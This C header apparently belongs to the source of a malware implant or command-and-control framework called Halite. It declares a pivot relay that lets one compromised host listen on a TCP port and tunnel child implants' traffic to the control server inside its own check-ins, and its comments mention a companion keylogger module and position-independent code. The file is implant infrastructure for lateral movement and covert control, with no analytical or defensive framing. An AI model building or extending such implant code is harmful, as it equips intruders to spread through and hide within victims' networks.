#ifndef IMPLANT_PIVOT_H
#define IMPLANT_PIVOT_H

/*
 * Beacon->beacon pivot relay (wire task 21 "pivot"; see docs/protocol.md
 * "Pivoting"). The parent implant listens on a TCP port; a CHILD implant
 * (a stock tcp-transport payload pointed at that port) connects once per
 * check-in and exchanges ONE complete Halite frame per connection. Each
 * accepted connection is one relay slot:
 *
 *   child frame in  -> queued in the slot -> rides the parent's NEXT
 *                      check-in as a CI_RELAY record (REL_ID + the raw
 *                      frame, header included)
 *   server reply    -> comes back wrapped in RS_RELAY (same REL_ID, the
 *                      child's COMPLETE response frame) -> written to the
 *                      slot's socket verbatim; the slot is freed
 *
 * The beacon loop never blocks on child sockets: a per-connection reader
 * thread does the blocking recv, and pivot_deliver (called from
 * handle_checkin_response) writes the reply with a bounded send timeout.
 * Queued frames survive until the check-in carrying them is ACKNOWLEDGED
 * (pivot_clear_relays, mirroring the pending-results queue); a frame whose
 * reply never arrives is reaped by pivot_sweep.
 *
 * Thread safety: the slot table is guarded by a tiny spinlock (the same
 * Interlocked* pattern as keylog.c - no api-table entry, PIC-safe). Only
 * the beacon thread frees QUEUED/ORPHAN slots (deliver/sweep/stop); a
 * reader thread frees its own slot only while it is still CONNECTED and
 * re-checks its rel_id under the lock, so a recycled slot index can never
 * be double-freed.
 */

#include "implant.h"

#define PIVOT_MAX_SLOTS 4          /* concurrent relayed child connections */
#define PIVOT_DEFAULT_BIND "127.0.0.1" /* bind when the task omits one */

/* One queued child frame, as handed to the check-in builder. The pointers
 * are pivot-owned and stable until the next beacon-thread pivot call. */
typedef struct {
    uint64_t        rel_id;
    const uint8_t  *frame; /* the COMPLETE child frame (header included) */
    size_t          len;
} pivot_relay_ref;

/* Starts (or replaces) the pivot listener on *port*, bound to *bind*
 * (NULL/empty -> PIVOT_DEFAULT_BIND). An already-running listener on a
 * DIFFERENT port is replaced (its slots close); the same port is a no-op.
 * Returns 0 (listening), 1 (already listening on this port) or -1 (a
 * required ws2_32 slot is missing, or socket/bind/listen failed). */
int pivot_start(uint32_t port, const char *bind);

/* Stops the listener and closes every relay slot. Returns 0, or -1 when
 * no listener is running. */
int pivot_stop(void);

/* 1 when a listener is running; *port_out (may be NULL) receives the port
 * it is bound to. */
int pivot_active(uint32_t *port_out);

/* Beacon-loop hooks (main.c) ------------------------------------------ */

/* Copies references to every QUEUED child frame into *out (up to
 * PIVOT_MAX_SLOTS entries) and returns the count. build_checkin_body wraps
 * each into a CI_RELAY record. */
size_t pivot_relay_refs(pivot_relay_ref *out);

/* Drops every queued frame buffer once the check-in that carried them was
 * acknowledged (mirrors clear_pending on the results queue). The slots and
 * their sockets stay until pivot_deliver writes the reply or pivot_sweep
 * reaps the orphan. */
void pivot_clear_relays(void);

/* Delivers one child's COMPLETE response frame (the REL_FRAME payload of
 * an RS_RELAY record) to the slot waiting on *rel_id*: writes it to the
 * child's socket and frees the slot. Returns 1 when delivered, 0 when the
 * rel_id is unknown or stale (the parent session is unaffected). */
int pivot_deliver(uint64_t rel_id, const void *frame, size_t len);

/* Reaps slots whose reply never arrived: orphans (acknowledged carrying
 * check-in, no RS_RELAY seen) after a minute, and queued frames stuck
 * behind a failing transport after half an hour. Called once per beacon
 * cycle; never blocks on socket I/O beyond closesocket. */
void pivot_sweep(void);

#endif /* IMPLANT_PIVOT_H */
